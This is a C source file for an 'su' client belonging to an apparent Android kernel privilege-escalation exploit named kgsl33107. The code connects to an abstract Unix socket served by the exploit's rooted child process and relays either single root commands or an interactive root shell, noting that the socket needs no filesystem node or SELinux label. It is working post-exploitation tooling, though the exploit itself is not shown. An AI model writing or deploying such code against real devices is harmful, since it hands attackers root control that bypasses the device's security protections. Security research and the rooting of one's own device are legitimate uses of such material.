/* su client for the kgsl33107 C/S root service.
 *
 * Connects to the abstract Unix socket hosted by the rooted child spawned by
 * kgsl33107, and relays stdio. Usage:
 *
 *   su -c "command ..."    run a root command, stream its output, exit
 *   su                     interactive root shell
 *
 * The server must already be running (`kgsl33107` exploit completed once in
 * this boot). Abstract namespace needs no filesystem node or SELinux label.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <stdint.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <sys/select.h>
#include <stddef.h>

#define SU_SOCK_NAME "kgsl33107_su"

static int connect_server(void)
{
	int s = socket(AF_UNIX, SOCK_STREAM, 0);
	if (s < 0) { fprintf(stderr, "su: socket: %s\n", strerror(errno)); return -1; }
	struct sockaddr_un a;
	memset(&a, 0, sizeof a);
	a.sun_family = AF_UNIX;
	a.sun_path[0] = '\0';                      /* abstract namespace */
	memcpy(a.sun_path + 1, SU_SOCK_NAME, strlen(SU_SOCK_NAME));
	socklen_t alen = (socklen_t)(offsetof(struct sockaddr_un, sun_path) +
	                             1 + strlen(SU_SOCK_NAME));
	if (connect(s, (struct sockaddr *)&a, alen) < 0) {
		fprintf(stderr, "su: connect: %s (is su server running?)\n",
		        strerror(errno));
		close(s);
		return -1;
	}
	return s;
}

/* Entry point called by kgsl33107's main when invoked as `su`. */
int su_main(int argc, char **argv)
{
	int s = connect_server();
	if (s < 0) return 1;

	/* Join remaining args into the command. `-c` may be argv[1] (normal
	 * `su -c cmd`) or argv[2] (`su -c cmd` with an extra leading arg). */
	char cmdbuf[8192];
	memset(cmdbuf, 0, sizeof cmdbuf);
	int ci = 0;
	if (argc >= 2 && !strcmp(argv[1], "-c")) ci = 2;
	else if (argc >= 3 && !strcmp(argv[2], "-c")) ci = 3;
	if (ci) {
		for (int i = ci; i < argc; i++) {
			strncat(cmdbuf, argv[i], sizeof(cmdbuf) - strlen(cmdbuf) - 1);
			if (i + 1 < argc)
				strncat(cmdbuf, " ", sizeof(cmdbuf) - strlen(cmdbuf) - 1);
		}
	}

	/* Protocol: 4-byte native-endian length, then command bytes. len=0
	 * means interactive shell. */
	uint32_t len = (uint32_t)strlen(cmdbuf);
	if (write(s, &len, 4) != 4 ||
	    (len && write(s, cmdbuf, len) != (ssize_t)len)) {
		fprintf(stderr, "su: write: %s\n", strerror(errno));
		close(s);
		return 1;
	}

	char buf[4096];
	ssize_t n;
	if (len) {
		/* command mode: stream output until server closes */
		while ((n = read(s, buf, sizeof buf)) > 0)
			if (write(1, buf, (size_t)n) != n) break;
		close(s);
		return 0;
	}

	/* Interactive: bidirectional forwarding. On stdin EOF (e.g. piped
	 * commands) half-close our write side so the shell can still finish and
	 * send its output back; do NOT exit early or the output is lost. */
	int stdin_eof = 0;
	for (;;) {
		fd_set r;
		FD_ZERO(&r);
		if (!stdin_eof) FD_SET(0, &r);
		FD_SET(s, &r);
		if (select(s + 1, &r, NULL, NULL, NULL) < 0) break;
		if (!stdin_eof && FD_ISSET(0, &r)) {
			n = read(0, buf, sizeof buf);
			if (n <= 0) { stdin_eof = 1; shutdown(s, SHUT_WR); }
			else if (write(s, buf, (size_t)n) != n) break;
		}
		if (FD_ISSET(s, &r)) {
			n = read(s, buf, sizeof buf);
			if (n <= 0) break;
			if (write(1, buf, (size_t)n) != n) break;
		}
	}
	close(s);
	return 0;
}
